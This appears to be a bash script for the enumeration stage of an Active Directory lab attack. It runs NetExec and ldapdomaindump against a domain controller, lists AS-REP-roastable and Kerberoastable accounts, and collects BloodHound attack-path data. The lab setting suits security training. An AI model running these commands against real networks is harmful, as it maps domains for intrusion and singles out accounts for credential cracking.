#!/usr/bin/env bash
# ============================================================================
# Stage 1: Enumeration
# Run from the attacker box (10.10.10.50) with initial foothold creds:
#   jdoe : <JDOE_LAB_PASSWORD>
# ============================================================================
set -euo pipefail

DC_IP="10.10.10.10"
DOMAIN="goadlite.local"
USER="jdoe"
read -r -s -p "Enter jdoe password: " PASS; echo

echo "[*] Basic SMB/host sweep with NetExec..."
nxc smb "$DC_IP" -u "$USER" -p "$PASS"

echo "[*] LDAP dump of domain objects (users, groups, computers, ACLs)..."
ldapdomaindump -u "${DOMAIN}\\${USER}" -p "$PASS" "ldap://$DC_IP" -o ./ldap_dump/

echo "[*] Pulling user list via NetExec LDAP module..."
nxc ldap "$DC_IP" -u "$USER" -p "$PASS" --users

echo "[*] Checking for accounts vulnerable to AS-REP Roasting (no pre-auth required)..."
nxc ldap "$DC_IP" -u "$USER" -p "$PASS" --asreproast asrep_candidates.txt

echo "[*] Checking for Kerberoastable accounts (SPN set on user objects)..."
nxc ldap "$DC_IP" -u "$USER" -p "$PASS" --kerberoasting kerberoast_candidates.txt

# ----------------------------------------------------------------------------
# BloodHound data collection.
# SharpHound.exe must be run FROM a domain-joined Windows host (WIN10 or any
# session you have on the domain) since it uses native Windows AD APIs.
# Copy SharpHound.exe to WIN10, then as jdoe run:
#
#   .\SharpHound.exe -c All -d goadlite.local --zipfilename goadlite_bh
#
# Pull the resulting zip back to the attacker box and upload it into the
# BloodHound GUI (or BloodHound CE's file upload).
#
# Alternative: use the Python-based collector (works straight from Linux,
# no need to touch a Windows host at all):
#   pip3 install bloodhound
#   bloodhound-python -u jdoe -p '<JDOE_LAB_PASSWORD>' -d goadlite.local -ns 10.10.10.10 -c All
# ----------------------------------------------------------------------------
echo "[*] Running bloodhound-python collector (Linux-native alternative to SharpHound)..."
bloodhound-python -u "$USER" -p "$PASS" -d "$DOMAIN" -ns "$DC_IP" -c All

echo "[+] Enumeration complete. Review asrep_candidates.txt and kerberoast_candidates.txt."
echo "[+] Load the bloodhound-python JSON output (or SharpHound zip) into the BloodHound UI next."
